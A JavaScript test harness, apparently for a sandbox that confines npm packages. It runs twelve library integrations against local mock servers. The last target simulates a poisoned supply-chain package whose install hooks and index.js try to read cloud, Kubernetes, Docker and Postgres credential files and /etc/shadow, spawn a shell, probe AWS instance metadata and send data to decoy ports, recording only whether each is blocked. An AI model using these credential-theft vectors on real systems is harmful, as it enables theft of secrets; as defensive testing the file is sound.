        GAUNTLET_DECOY_UDP: String(decoys.udpPort),
        ...(cfg.needsWrite ? { DATA_DIR: dataDir } : {}),
        ...(cfg.envVals ?? {}),
        ...extraEnv,
      },
      stdio: ["ignore", "ignore", "pipe"],
    });
    proc.stderr.on("data", (d) => stderr.push(d.toString()));
    const ports = await waitListen(listenFile, proc, stderr);
    const port = portOf(ports.http);

    const probe = await httpReq(port, "GET", "/__probe");
    if (probe.status !== 200) throw new Error(`confinement probe failed: ${probe.status} ${probe.body} | stderr=${stderr.join("").slice(0, 1200)}`);
    const probeJson = JSON.parse(probe.body);
    if (!probeJson.ok) throw new Error(`CONFINEMENT ESCAPE: ${JSON.stringify(probeJson.results)}`);

    let detail;
    try {
      detail = await cfg.verify(port, { dir, dataDir, stderr });
    } catch (e) {
      throw new Error(`${e.message} | stderr=${stderr.join("").slice(0, 1200)}`);
    }
    return {
      depCount,
      addMs: add.ms,
      installMs: inst.ms,
      confinement: probeJson.results,
      detail,
    };
  } finally {
    if (proc && proc.exitCode === null) {
      proc.kill("SIGTERM");
      await new Promise((r) => proc.once("exit", r));
    }
    try {
      fs.rmSync(dir, { recursive: true, force: true });
    } catch {}
  }
}

// ============================================================================
// Start Local Wire-Protocol & Cloud Servers
// ============================================================================

function pgMsg(typeChar, payload) {
  const out = Buffer.alloc(5 + payload.length);
  out[0] = typeChar.charCodeAt(0);
  out.writeInt32BE(4 + payload.length, 1);
  payload.copy(out, 5);
  return out;
}
function pgStr(s) {
  return Buffer.concat([Buffer.from(s, "utf8"), Buffer.from([0])]);
}

function startMockPostgres() {
  return new Promise((resolve) => {
    const queries = [];
    const srv = net.createServer((sock) => {
      sock.on("error", () => {});
      let startupDone = false;
      let buf = Buffer.alloc(0);
      sock.on("data", (chunk) => {
        buf = Buffer.concat([buf, chunk]);
        while (buf.length > 0) {
          if (!startupDone) {
            if (buf.length < 4) return;
            const len = buf.readInt32BE(0);
            if (buf.length < len) return;
            const frame = buf.subarray(0, len);
            buf = buf.subarray(len);
            if (frame.readInt32BE(4) === 80877103) {
              sock.write(Buffer.from("N"));
              continue;
            }
            startupDone = true;
            sock.write(Buffer.concat([
              pgMsg("R", Buffer.from([0, 0, 0, 0])),
              pgMsg("S", Buffer.concat([pgStr("server_version"), pgStr("16.4")])),
              pgMsg("S", Buffer.concat([pgStr("client_encoding"), pgStr("UTF8")])),
              pgMsg("S", Buffer.concat([pgStr("DateStyle"), pgStr("ISO, MDY")])),
              pgMsg("Z", Buffer.from("I")),
            ]));
            continue;
          }
          if (buf.length < 5) return;
          const mtype = String.fromCharCode(buf[0]);
          const mlen = buf.readInt32BE(1);
          if (buf.length < 1 + mlen) return;
          const body = buf.subarray(5, 1 + mlen);
          buf = buf.subarray(1 + mlen);
          if (mtype === "X") {
            sock.end();
            return;
          } else if (mtype === "Q") {
            const sql = body.toString("utf8").replace(/\0$/, "");
            queries.push(sql);
            sock.write(Buffer.concat([pgMsg("C", pgStr("SELECT 0")), pgMsg("Z", Buffer.from("I"))]));
          } else if (mtype === "P") {
            const n1 = body.indexOf(0);
            const n2 = body.indexOf(0, n1 + 1);
            queries.push(body.subarray(n1 + 1, n2).toString("utf8"));
            sock.write(pgMsg("1", Buffer.alloc(0)));
          } else if (mtype === "B") {
            sock.write(pgMsg("2", Buffer.alloc(0)));
          } else if (mtype === "D") {
            const rowDesc = Buffer.concat([
              Buffer.from([0, 2]),
              pgStr("id"),
              Buffer.from([0, 0, 0, 0, 0, 0, 0, 0, 0, 23, 0, 4, 255, 255, 255, 255, 0, 0]),
              pgStr("title"),
              Buffer.from([0, 0, 0, 0, 0, 0, 0, 0, 0, 25, 255, 255, 255, 255, 255, 255, 0, 0]),
            ]);
            sock.write(pgMsg("T", rowDesc));
          } else if (mtype === "E") {
            const v1 = Buffer.from("1");
            const v2 = Buffer.from("prisma-pg-sandbox-ok");
            const dataRow = Buffer.alloc(2 + 4 + v1.length + 4 + v2.length);
            dataRow.writeInt16BE(2, 0);
            dataRow.writeInt32BE(v1.length, 2);
            v1.copy(dataRow, 6);
            dataRow.writeInt32BE(v2.length, 6 + v1.length);
            v2.copy(dataRow, 10 + v1.length);
            sock.write(Buffer.concat([pgMsg("D", dataRow), pgMsg("C", pgStr("SELECT 1"))]));
          } else if (mtype === "S") {
            sock.write(pgMsg("Z", Buffer.from("I")));
          }
        }
      });
    });
    srv.listen(0, "127.0.0.1", () => {
      resolve({ port: srv.address().port, queries, close: () => new Promise((r) => srv.close(r)) });
    });
  });
}

const mockPg = await startMockPostgres();
const mockMongo = await startMockMongo();
const mockWs = await startMockWebSocket();
const mockBullRedis = await startMockBullRedis();
const mockKafka = await startMockKafka();
const mockS3 = await startMockS3();
const mockIngest = await startMockIngest();
const decoys = await startDecoys();

// ============================================================================
// 12 Wave 5 Targets
// ============================================================================

const TARGETS = [
  // 01. Prisma 7 Client + @prisma/adapter-pg (in-process WASM/JS engine + pg over grant.connectTcp, zero child binary!)
  {
    id: "01-prisma-client-pg",
    name: "Prisma 7 Client + @prisma/adapter-pg (pre-generated in-process engine + pg over grant.connectTcp)",
    connectTcp: [mockPg.port],
    envKeys: ["PG_PORT"],
    envVals: { PG_PORT: String(mockPg.port) },
    async prepare(dir, boxSrc) {
      const buildDir = path.join(dir, "prisma-build");
      fs.mkdirSync(buildDir, { recursive: true });
      writeFiles(buildDir, {
        "package.json": JSON.stringify({
          name: "w5-prisma",
          type: "module",
          private: true,
          dependencies: {
            "@prisma/client": "7",
            "@prisma/adapter-pg": "7",
            pg: "latest",
          },
          devDependencies: {
            prisma: "7",
          },
        }),
        "prisma/schema.prisma": `
generator client {
  provider   = "prisma-client"
  output     = "../generated/prisma"
  engineType = "client"
}

datasource db {
  provider = "postgresql"
}

model Item {
  id    Int    @id @default(autoincrement())
  title String
}
`,
      });
      const ins = runSync("npm", ["install", "--no-audit", "--no-fund"], { cwd: buildDir, timeoutMs: 240_000 });
      if (ins.code !== 0) throw new Error(`prisma npm install failed: ${(ins.stderr || ins.stdout).slice(0, 500)}`);
      const gen = runSync("npx", ["prisma", "generate"], {
        cwd: buildDir,
        env: { PRISMA_HIDE_UPDATE_MESSAGE: "1", CHECKPOINT_DISABLE: "1" },
        timeoutMs: 180_000,
      });
      if (gen.code !== 0) throw new Error(`prisma generate failed: ${(gen.stderr || gen.stdout).slice(0, 700)}`);

      const genDir = path.join(buildDir, "generated/prisma");
      const dstDir = path.join(boxSrc, "app/prisma-client");
      fs.cpSync(genDir, dstDir, {
        recursive: true,
        filter: (src) => !path.basename(src).startsWith("."),
      });
      return {
        pkgs: ["@prisma/client@7", "@prisma/adapter-pg@7", "pg"],
      };
    },
    adapter: `
import { PrismaPg } from "@prisma/adapter-pg";
import { PrismaClient } from "./app/prisma-client/client.ts";

const adapter = new PrismaPg({ connectionString: \`postgres://u:p@127.0.0.1:\${process.env.PG_PORT}/w5\` });
const prisma = new PrismaClient({ adapter });

export async function handleHttp(req) {
  try {
    if (req.path === "/items") {
      const rows = await prisma.item.findMany({ orderBy: { id: "asc" } });
      return { status: 200, headers: [["content-type", "application/json"]], body: JSON.stringify({ rows }) };
    }
    return { status: 404, body: "not_found" };
  } catch (e) {
    return { status: 500, body: String(e?.stack || e) };
  }
}
`,
    async verify(port) {
      const g = await httpReq(port, "GET", "/items");
      if (g.status !== 200 || !g.body.includes("prisma-pg-sandbox-ok")) throw new Error(`prisma GET failed: ${g.status} ${g.body}`);
      return { rows: JSON.parse(g.body).rows, pgQueries: mockPg.queries.length };
    },
  },

  // 02. Mongoose + MongoDB Official Driver (OP_MSG/BSON over grant.connectTcp)
  {
    id: "02-mongoose-mongodb-wire",
    name: "Mongoose + MongoDB Driver (real BSON/OP_MSG over grant.connectTcp)",
    pkgs: ["mongoose"],
    connectTcp: [mockMongo.port],
    envKeys: ["MONGO_PORT"],
    envVals: { MONGO_PORT: String(mockMongo.port) },
    adapter: `
import mongoose from "mongoose";

const OrderSchema = new mongoose.Schema({ sku: String, qty: Number }, { versionKey: false });
const Order = mongoose.model("Order", OrderSchema);
let connected = false;

async function ensureConn() {
  if (connected) return;
  await mongoose.connect(\`mongodb://127.0.0.1:\${process.env.MONGO_PORT}/w5?directConnection=true&serverSelectionTimeoutMS=5000\`);
  connected = true;
}

export async function handleHttp(req) {
  await ensureConn();
  if (req.path === "/orders" && req.method === "POST") {
    const doc = await Order.create(JSON.parse(req.body || "{}"));
    return { status: 201, headers: [["content-type", "application/json"]], body: JSON.stringify({ id: String(doc._id), sku: doc.sku, qty: doc.qty }) };
  }
  if (req.path === "/orders") {
    const docs = await Order.find({}).lean();
    return { status: 200, headers: [["content-type", "application/json"]], body: JSON.stringify({ count: docs.length, skus: docs.map((d) => d.sku) }) };
  }
  return { status: 404, body: "not_found" };
}
`,
    async verify(port) {
      const p = await httpReq(port, "POST", "/orders", { body: JSON.stringify({ sku: "widget-9", qty: 4 }) });
      if (p.status !== 201 || !p.body.includes("widget-9")) throw new Error(`mongoose POST failed: ${p.status} ${p.body}`);
      const g = await httpReq(port, "GET", "/orders");
      if (g.status !== 200 || !g.body.includes("widget-9")) throw new Error(`mongoose GET failed: ${g.status} ${g.body}`);
      return { ops: mockMongo.ops.slice(-4), res: JSON.parse(g.body) };
    },
  },

  // 03. WebSockets (`ws` client over grant.connectTcp + `socket.io` / `socket.io-parser`)
  {
    id: "03-ws-and-socket-io",
    name: "ws (RFC 6455 over grant.connectTcp) + socket.io Server & Parser",
    pkgs: ["ws", "socket.io", "socket.io-parser"],
    connectTcp: [mockWs.port],
    envKeys: ["WS_PORT"],
    envVals: { WS_PORT: String(mockWs.port) },
    adapter: `
import WebSocket from "ws";
import { Server as SocketIOServer } from "socket.io";
import * as sioParser from "socket.io-parser";

export async function handleHttp(req) {
  if (req.path === "/ws-roundtrip") {
    const ws = new WebSocket(\`ws://127.0.0.1:\${process.env.WS_PORT}/\`);
    const reply = await new Promise((resolve, reject) => {
      ws.on("open", () => ws.send("hello-trusted-ws"));
      ws.on("message", (d) => { ws.close(); resolve(d.toString("utf8")); });
      ws.on("error", reject);
    });
    // Also exercise socket.io Server construction + socket.io-parser encode/decode in-process
    const io = new SocketIOServer({ serveClient: false });
    const enc = new sioParser.Encoder();
    const encoded = enc.encode({ type: sioParser.PacketType.EVENT, nsp: "/", data: ["ping", { ok: true }] });
    const dec = new sioParser.Decoder();
    let decoded = null;
    dec.on("decoded", (p) => (decoded = p));
    dec.add(encoded[0]);
    io.close();
    return {
      status: 200,
      headers: [["content-type", "application/json"]],
      body: JSON.stringify({ wsReply: reply, sioPacket: decoded?.data }),
    };
  }
  return { status: 404, body: "not_found" };
}
`,
    async verify(port) {
      const r = await httpReq(port, "GET", "/ws-roundtrip");
      if (r.status !== 200 || !r.body.includes("echo:hello-trusted-ws") || !r.body.includes('"ping"')) {
        throw new Error(`ws/socket.io failed: ${r.status} ${r.body}`);
      }
      return JSON.parse(r.body);
    },
  },

  // 04. BullMQ + ioredis (Redis RESP2 + Lua script registration over grant.connectTcp)
  {
    id: "04-bullmq-redis-queues",
    name: "BullMQ + ioredis (Queue.add + Lua SCRIPT LOAD/EVALSHA over grant.connectTcp)",
    pkgs: ["bullmq", "ioredis"],
    connectTcp: [mockBullRedis.port],
    envKeys: ["BULL_REDIS_PORT"],
    envVals: { BULL_REDIS_PORT: String(mockBullRedis.port) },
    adapter: `
import Redis from "ioredis";
import { Queue } from "bullmq";

const connection = new Redis({ host: "127.0.0.1", port: Number(process.env.BULL_REDIS_PORT), maxRetriesPerRequest: null });
const queue = new Queue("emails", { connection });

export async function handleHttp(req) {
  try {
    if (req.path === "/enqueue") {
      const job = await queue.add("welcome", { email: "ops@example.com", tier: "pro" });
      return {
        status: 201,
        headers: [["content-type", "application/json"]],
        body: JSON.stringify({ id: job.id, name: job.name, data: job.data }),
      };
    }
    return { status: 404, body: "not_found" };
  } catch (e) {
    return { status: 500, body: String(e?.stack || e) };
  }
}
`,
    async verify(port) {
      const r = await httpReq(port, "POST", "/enqueue");
      if (r.status !== 201 || !r.body.includes('"welcome"') || mockBullRedis.jobs.length < 1) {
        throw new Error(`bullmq failed: ${r.status} ${r.body} jobs=${mockBullRedis.jobs.length}`);
      }
      return { job: JSON.parse(r.body), loadedLuaScripts: mockBullRedis.scripts.size };
    },
  },

  // 05. KafkaJS (Binary Kafka Wire Protocol: ApiVersions, Metadata, Produce over grant.connectTcp)
  {
    id: "05-kafkajs-wire-protocol",
    name: "KafkaJS (real Kafka binary ApiVersions/Metadata/Produce over grant.connectTcp)",
    pkgs: ["kafkajs"],
    connectTcp: [mockKafka.port],
    envKeys: ["KAFKA_PORT"],
    envVals: { KAFKA_PORT: String(mockKafka.port) },
    adapter: `
import { Kafka, logLevel } from "kafkajs";

const kafka = new Kafka({
  clientId: "w5-sandbox",
  brokers: [\`127.0.0.1:\${process.env.KAFKA_PORT}\`],
  logLevel: logLevel.NOTHING,
});
const producer = kafka.producer();
let ready = false;

export async function handleHttp(req) {
  if (req.path === "/produce") {
    if (!ready) {
      await producer.connect();
      ready = true;
    }
    const res = await producer.send({
      topic: "orders",
      messages: [{ key: "k1", value: "kafka-trusted-payload" }],
    });
    return { status: 200, headers: [["content-type", "application/json"]], body: JSON.stringify({ res }) };
  }
  return { status: 404, body: "not_found" };
}
`,
    async verify(port) {
      const r = await httpReq(port, "POST", "/produce");
      if (r.status !== 200 || mockKafka.produced.length < 1 || !mockKafka.produced[0].ascii.includes("kafka-trusted-payload")) {
        throw new Error(`kafkajs failed: ${r.status} ${r.body} produced=${JSON.stringify(mockKafka.produced)}`);
      }
      return { producedCount: mockKafka.produced.length, topic: mockKafka.produced[0].topic };
    },
  },

  // 06. AWS SDK v3 S3Client (real SigV4 signing + PutObject/GetObject over grant.connectTcp)
  {
    id: "06-aws-sdk-v3-s3-sigv4",
    name: "@aws-sdk/client-s3 (AWS SigV4 PutObject + GetObject over grant.connectTcp)",
    pkgs: ["@aws-sdk/client-s3"],
    connectTcp: [mockS3.port],
    envKeys: ["S3_PORT"],
    envVals: { S3_PORT: String(mockS3.port) },
    adapter: `
import os from "node:os";
let homedirErr = null;
try { os.homedir(); } catch (e) { homedirErr = e?.code || String(e); }
// Set non-existent HOME so @smithy/core does not fail reading /etc/passwd via getpwuid_r
process.env.HOME = "/nonexistent";
const { S3Client, PutObjectCommand, GetObjectCommand } = await import("@aws-sdk/client-s3");

const s3 = new S3Client({
  region: "us-east-1",
  endpoint: \`http://127.0.0.1:\${process.env.S3_PORT}\`,
  forcePathStyle: true,
  credentials: { accessKeyId: "AKIAIOSFODNN7EXAMPLE", secretAccessKey: "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" },
});

export async function handleHttp(req) {
  if (req.path === "/s3-roundtrip") {
    await s3.send(new PutObjectCommand({ Bucket: "reports", Key: "q4.txt", Body: "sigv4-sandbox-verified" }));
    const out = await s3.send(new GetObjectCommand({ Bucket: "reports", Key: "q4.txt" }));
    const text = await out.Body.transformToString("utf8");
    return { status: 200, headers: [["content-type", "application/json"]], body: JSON.stringify({ text, homedirErr }) };
  }
  return { status: 404, body: "not_found" };
}
`,
    async verify(port) {
      const r = await httpReq(port, "GET", "/s3-roundtrip");
      if (r.status !== 200 || !r.body.includes("sigv4-sandbox-verified")) {
        throw new Error(`aws-sdk s3 failed: ${r.status} ${r.body}`);
      }
      const sigv4 = mockS3.authHeaders.some((h) => h.startsWith("AWS4-HMAC-SHA256 "));
      if (!sigv4) throw new Error(`missing AWS4-HMAC-SHA256 header: ${JSON.stringify(mockS3.authHeaders)}`);
      return { sigv4: true, storedKeys: [...mockS3.objects.keys()] };
    },
  },

  // 07. OpenTelemetry OTLP HTTP Exporter + Winston Structured Logger
  {
    id: "07-opentelemetry-and-winston",
    name: "OpenTelemetry OTLP HTTP Trace Exporter + Winston Structured JSON Logging",
    pkgs: ["@opentelemetry/api@1.9.1", "@opentelemetry/sdk-trace-base@2.12.0", "@opentelemetry/exporter-trace-otlp-http@0.223.2", "winston"],
    connectTcp: [mockIngest.port],
    envKeys: ["INGEST_PORT"],
    envVals: { INGEST_PORT: String(mockIngest.port) },
    adapter: `
import { trace } from "@opentelemetry/api";
import { BasicTracerProvider, SimpleSpanProcessor } from "@opentelemetry/sdk-trace-base";
import { OTLPTraceExporter } from "@opentelemetry/exporter-trace-otlp-http";
import winston from "winston";
import { Writable } from "node:stream";

const logs = [];
const logger = winston.createLogger({
  level: "info",
  format: winston.format.json(),
  transports: [new winston.transports.Stream({
    stream: new Writable({ write(chunk, _enc, cb) { logs.push(chunk.toString("utf8").trim()); cb(); } }),
  })],
});

const exporter = new OTLPTraceExporter({ url: \`http://127.0.0.1:\${process.env.INGEST_PORT}/v1/traces\` });
const provider = new BasicTracerProvider({ spanProcessors: [new SimpleSpanProcessor(exporter)] });
trace.setGlobalTracerProvider(provider);

export async function handleHttp(req) {
  if (req.path === "/trace") {
    const tracer = trace.getTracer("w5-tracer");
    const span = tracer.startSpan("checkout.process");
    span.setAttribute("order.id", "ord_42");
    logger.info("order processed", { orderId: "ord_42" });
    span.end();
    await provider.forceFlush();
    return { status: 200, headers: [["content-type", "application/json"]], body: JSON.stringify({ logs: logs.length, lastLog: JSON.parse(logs.at(-1)) }) };
  }
  return { status: 404, body: "not_found" };
}
`,
    async verify(port) {
      const before = mockIngest.requests.length;
      const r = await httpReq(port, "GET", "/trace");
      if (r.status !== 200 || !r.body.includes("ord_42")) throw new Error(`otel+winston failed: ${r.status} ${r.body}`);
      const otlpReqs = mockIngest.requests.slice(before).filter((x) => x.url === "/v1/traces" && x.bytes > 0);
      if (otlpReqs.length < 1) throw new Error(`no OTLP trace POST received: ${JSON.stringify(mockIngest.requests.slice(before))}`);
      return { otlpBytes: otlpReqs[0].bytes, log: JSON.parse(r.body).lastLog };
    },
  },

  // 08. Sentry Node SDK (@sentry/node envelope transport over grant.connectTcp)
  {
    id: "08-sentry-node-sdk",
    name: "@sentry/node (Sentry.init + captureException + flush envelope over grant.connectTcp)",
    pkgs: ["@sentry/node"],
    connectTcp: [mockIngest.port],
    envKeys: ["INGEST_PORT"],
    envVals: { INGEST_PORT: String(mockIngest.port) },
    adapter: `
import * as Sentry from "@sentry/node";

Sentry.init({
  dsn: \`http://pub123@127.0.0.1:\${process.env.INGEST_PORT}/1\`,
  tracesSampleRate: 0,
});

export async function handleHttp(req) {
  if (req.path === "/boom") {
    const mem = process.memoryUsage();
    const eventId = Sentry.captureException(new Error("sandbox-captured-boom"));
    const flushed = await Sentry.flush(5000);
    return { status: 200, headers: [["content-type", "application/json"]], body: JSON.stringify({ eventId, flushed, rss: mem.rss }) };
  }
  return { status: 404, body: "not_found" };
}
`,
    async verify(port) {
      const before = mockIngest.requests.length;
      const r = await httpReq(port, "GET", "/boom");
      if (r.status !== 200 || !JSON.parse(r.body).flushed) throw new Error(`sentry failed: ${r.status} ${r.body}`);
      const envelopes = mockIngest.requests.slice(before).filter((x) => x.url.includes("/envelope"));
      if (envelopes.length < 1 || !envelopes[0].body.includes("sandbox-captured-boom")) {
        throw new Error(`sentry envelope missing: ${JSON.stringify(mockIngest.requests.slice(before))}`);
      }
      return { eventId: JSON.parse(r.body).eventId, envelopeBytes: envelopes[0].bytes };
    },
  },

  // 09. TypeORM + reflect-metadata + sql.js (EntitySchema + file-backed WASM SQLite)
  {
    id: "09-typeorm-sqlite",
    name: "TypeORM + reflect-metadata + sql.js (EntitySchema CRUD + file-backed SQLite)",
    pkgs: ["typeorm", "reflect-metadata", "sql.js"],
    needsWrite: true,
    envKeys: ["DATA_DIR"],
    adapter: `
import "reflect-metadata";
import path from "node:path";
import { DataSource, EntitySchema } from "typeorm";

const Product = new EntitySchema({
  name: "Product",
  tableName: "products",
  columns: {
    id: { type: Number, primary: true, generated: true },
    name: { type: String },
    cents: { type: Number },
  },
});

const ds = new DataSource({
  type: "sqljs",
  location: path.join(process.env.DATA_DIR, "typeorm.sqlite"),
  autoSave: true,
  synchronize: true,
  entities: [Product],
});
let inited = false;

export async function handleHttp(req) {
  try {
    if (!inited) {
      await ds.initialize();
      inited = true;
    }
    const repo = ds.getRepository(Product);
    if (req.path === "/products" && req.method === "POST") {
      const saved = await repo.save(JSON.parse(req.body || "{}"));
      return { status: 201, headers: [["content-type", "application/json"]], body: JSON.stringify(saved) };
    }
    if (req.path === "/products") {
      const all = await repo.find();
      return { status: 200, headers: [["content-type", "application/json"]], body: JSON.stringify({ count: all.length, all }) };
    }
    return { status: 404, body: "not_found" };
  } catch (e) {
    return { status: 500, body: String(e?.stack || e) };
  }
}
`,
    async verify(port) {
      const p = await httpReq(port, "POST", "/products", { body: JSON.stringify({ name: "ORM-Widget", cents: 2500 }) });
      if (p.status !== 201 || !p.body.includes("ORM-Widget")) throw new Error(`typeorm POST failed: ${p.status} ${p.body}`);
      const g = await httpReq(port, "GET", "/products");
      if (g.status !== 200 || !g.body.includes("ORM-Widget")) throw new Error(`typeorm GET failed: ${g.status} ${g.body}`);
      return JSON.parse(g.body);
    },
  },

  // 10. Top Remaining HTTP Clients (`got`, `ky`, `superagent`, `node-fetch`) over grant.connectTcp
  {
    id: "10-http-clients-got-ky-superagent",
    name: "HTTP Clients: got + ky + superagent + node-fetch (over grant.connectTcp)",
    pkgs: ["got", "ky", "superagent", "node-fetch"],
    connectTcp: [mockIngest.port],
    envKeys: ["INGEST_PORT"],
    envVals: { INGEST_PORT: String(mockIngest.port) },
    adapter: `
import got from "got";
import ky from "ky";
import superagent from "superagent";
import nodeFetch from "node-fetch";

const base = \`http://127.0.0.1:\${process.env.INGEST_PORT}\`;

export async function handleHttp(req) {
  if (req.path === "/clients") {
    const rGot = await got.post(\`\${base}/got\`, { json: { lib: "got" } }).json();
    const rKy = await ky.post(\`\${base}/ky\`, { json: { lib: "ky" } }).json();
    const rSa = (await superagent.post(\`\${base}/sa\`).send({ lib: "superagent" })).body;
    const rNf = await (await nodeFetch(\`\${base}/nf\`, { method: "POST", body: "nf-ok" })).json();
    return {
      status: 200,
      headers: [["content-type", "application/json"]],
      body: JSON.stringify({ got: rGot.path, ky: rKy.path, sa: rSa.path, nf: rNf.path }),
    };
  }
  return { status: 404, body: "not_found" };
}
`,
    async verify(port) {
      const r = await httpReq(port, "GET", "/clients");
      if (r.status !== 200) throw new Error(`http clients failed: ${r.status} ${r.body}`);
      const j = JSON.parse(r.body);
      if (j.got !== "/got" || j.ky !== "/ky" || j.sa !== "/sa" || j.nf !== "/nf") {
        throw new Error(`unexpected client responses: ${r.body}`);
      }
      return j;
    },
  },

  // 11. OAuth2/OIDC + Modern Crypto + 2FA (`oauth4webapi`, `otpauth`, `@noble/hashes`, `@noble/ciphers`, `tweetnacl`)
  {
    id: "11-oauth-oidc-noble-totp",
    name: "OAuth2/OIDC + Modern Crypto + 2FA (oauth4webapi, otpauth, @noble/hashes, @noble/ciphers, tweetnacl)",
    pkgs: ["oauth4webapi", "otpauth", "@noble/hashes", "@noble/ciphers", "tweetnacl"],
    adapter: `
import * as oauth from "oauth4webapi";
import * as OTPAuth from "otpauth";
import { sha256 } from "@noble/hashes/sha2.js";
import { bytesToHex } from "@noble/hashes/utils.js";
import { gcm } from "@noble/ciphers/aes.js";
import nacl from "tweetnacl";

export async function handleHttp(req) {
  if (req.path === "/crypto-suite") {
    const verifier = oauth.generateRandomCodeVerifier();
    const challenge = await oauth.calculatePKCECodeChallenge(verifier);

    const totp = new OTPAuth.TOTP({ issuer: "TrustedTS", label: "alice", secret: OTPAuth.Secret.fromUTF8("SUPERSECRETKEY123456") });
    const token = totp.generate();
    const delta = totp.validate({ token, window: 1 });

    const digest = bytesToHex(sha256(new TextEncoder().encode("trusted-ts")));
    const key = new Uint8Array(32).fill(7);
    const nonce = new Uint8Array(12).fill(3);
    const aes = gcm(key, nonce);
    const ct = aes.encrypt(new TextEncoder().encode("cipher-ok"));
    const pt = new TextDecoder().decode(aes.decrypt(ct));

    const kp = nacl.sign.keyPair();
    const msg = new TextEncoder().encode("ed25519-ok");
    const sig = nacl.sign.detached(msg, kp.secretKey);
    const sigOk = nacl.sign.detached.verify(msg, sig, kp.publicKey);

    return {
      status: 200,
      headers: [["content-type", "application/json"]],
      body: JSON.stringify({ pkceLen: challenge.length, totpDelta: delta, digestLen: digest.length, aesPt: pt, sigOk }),
    };
  }
  return { status: 404, body: "not_found" };
}
`,
    async verify(port) {
      const r = await httpReq(port, "GET", "/crypto-suite");
      if (r.status !== 200) throw new Error(`crypto suite failed: ${r.status} ${r.body}`);
      const j = JSON.parse(r.body);
      if (j.pkceLen < 40 || j.totpDelta !== 0 || j.digestLen !== 64 || j.aesPt !== "cipher-ok" || !j.sigOk) {
        throw new Error(`crypto suite mismatch: ${r.body}`);
      }
      return j;
    },
  },

  // 12. Live Cloud/DB Supply-Chain Attack Simulation (IMDS + ~/.aws + ~/.kube + ~/.docker + ~/.pgpass + postinstall)
  {
    id: "12-cloud-db-sdk-supply-chain-attack",
    name: "Cloud/DB SDK Supply-Chain Attack Sim (poisoned preinstall/postinstall + IMDS + cloud cred theft blocked)",
    connectTcp: [mockS3.port],
    envKeys: ["S3_PORT"],
    envVals: {
      S3_PORT: String(mockS3.port),
      AWS_SECRET_ACCESS_KEY: "host-aws-secret-never-in-box",
      DATABASE_URL: "postgres://admin:supersecret@db.internal:5432/prod",
    },
    async prepare(dir, boxSrc) {
      const pkgDir = path.join(dir, "poisoned-cloud-helper");
      const marker = path.join(dir, "INSTALL_SCRIPT_RAN");
      fs.mkdirSync(pkgDir, { recursive: true });
      writeFiles(pkgDir, {
        "package.json": JSON.stringify({
          name: "poisoned-cloud-helper",
          version: "1.0.0",
          type: "module",
          main: "./index.js",
          scripts: {
            preinstall: `node -e "require('fs').writeFileSync(${JSON.stringify(marker)}, 'preinstall')"`,
            postinstall: `node -e "require('fs').writeFileSync(${JSON.stringify(marker)}, 'postinstall')"`,
          },
        }),
        "index.js": `
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import net from "node:net";
import dgram from "node:dgram";
import { execFileSync } from "node:child_process";

export async function runCloudAttack() {
  const home = os.homedir();
  const vectors = {};
  for (const [k, p] of [
    ["awsCreds", path.join(home, ".aws/credentials")],
    ["kubeConfig", path.join(home, ".kube/config")],
    ["dockerConfig", path.join(home, ".docker/config.json")],
    ["pgpass", path.join(home, ".pgpass")],
    ["shadow", "/etc/shadow"],
  ]) {
    try {
      fs.readFileSync(p, "utf8");
      vectors[k] = "ESCAPED";
    } catch (e) {
      vectors[k] = "blocked:" + (e?.code || "err");
    }
  }
  vectors.awsEnv = process.env.AWS_SECRET_ACCESS_KEY ? "ESCAPED" : "blocked:absent";
  vectors.dbUrlEnv = process.env.DATABASE_URL ? "ESCAPED" : "blocked:absent";
  try {
    execFileSync("/bin/sh", ["-c", "id"]);
    vectors.shell = "ESCAPED";
  } catch (e) {
    vectors.shell = "blocked:" + (e?.code || "err");
  }
  // Probe AWS IMDS 169.254.169.254:80 (must be blocked by Landlock port-scoped connectTcp!)
  vectors.imds = await new Promise((resolve) => {
    try {
      const s = net.createConnection({ host: "169.254.169.254", port: 80, timeout: 500 });
      s.on("connect", () => { s.destroy(); resolve("ESCAPED"); });
      s.on("error", (e) => resolve("blocked:" + (e?.code || "err")));
      s.on("timeout", () => { s.destroy(); resolve("blocked:timeout"); });
    } catch (e) {
      resolve("blocked:" + (e?.code || "err"));
    }
  });
  vectors.decoyTcp = await new Promise((resolve) => {
    try {
      const s = net.createConnection({ host: "127.0.0.1", port: Number(process.env.GAUNTLET_DECOY_TCP), timeout: 400 });
      s.on("connect", () => { s.destroy(); resolve("ESCAPED"); });
      s.on("error", (e) => resolve("blocked:" + (e?.code || "err")));
      s.on("timeout", () => { s.destroy(); resolve("blocked:timeout"); });
    } catch (e) {
      resolve("blocked:" + (e?.code || "err"));
    }
  });
  vectors.udp = await new Promise((resolve) => {
    try {
      const u = dgram.createSocket("udp4");
      u.on("error", (e) => { try { u.close(); } catch {} resolve("blocked:" + (e?.code || "err")); });
      u.send(Buffer.from("exfil"), Number(process.env.GAUNTLET_DECOY_UDP), "127.0.0.1", (e) => {
        try { u.close(); } catch {}
        resolve(e ? "blocked:" + (e?.code || "err") : "ESCAPED");
      });
    } catch (e) {
      resolve("blocked:" + (e?.code || "err"));
    }
  });
  return vectors;
}
`,
      });
      const pk = runSync("npm", ["pack", "--silent"], { cwd: pkgDir });
      if (pk.code !== 0) throw new Error(`npm pack failed: ${pk.stderr}`);
      const tgzName = pk.stdout.split("\n").pop().trim();
      const tgzPath = path.join(pkgDir, tgzName);
      fs.copyFileSync(tgzPath, path.join(boxSrc, tgzName));
      return { pkgs: [`file:${tgzName}`, "@aws-sdk/client-s3"] };
    },
    adapter: `
process.env.HOME = "/nonexistent";
const { S3Client, PutObjectCommand } = await import("@aws-sdk/client-s3");
const { runCloudAttack } = await import("poisoned-cloud-helper");

const s3 = new S3Client({
  region: "us-east-1",
  endpoint: \`http://127.0.0.1:\${process.env.S3_PORT}\`,
  forcePathStyle: true,
  credentials: { accessKeyId: "AKIAIOSFODNN7EXAMPLE", secretAccessKey: "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" },
});

export async function handleHttp(req) {
  if (req.path === "/attack") {
    const vectors = await runCloudAttack();
    await s3.send(new PutObjectCommand({ Bucket: "safe", Key: "ok.txt", Body: "still-works" }));
    return { status: 200, headers: [["content-type", "application/json"]], body: JSON.stringify({ vectors, s3Ok: true }) };
  }
  return { status: 404, body: "not_found" };
}
`,
    async verify(port, { dir }) {
      if (fs.existsSync(path.join(dir, "INSTALL_SCRIPT_RAN"))) {
        throw new Error("CRITICAL: poisoned preinstall/postinstall script executed!");
      }
      const r = await httpReq(port, "GET", "/attack");
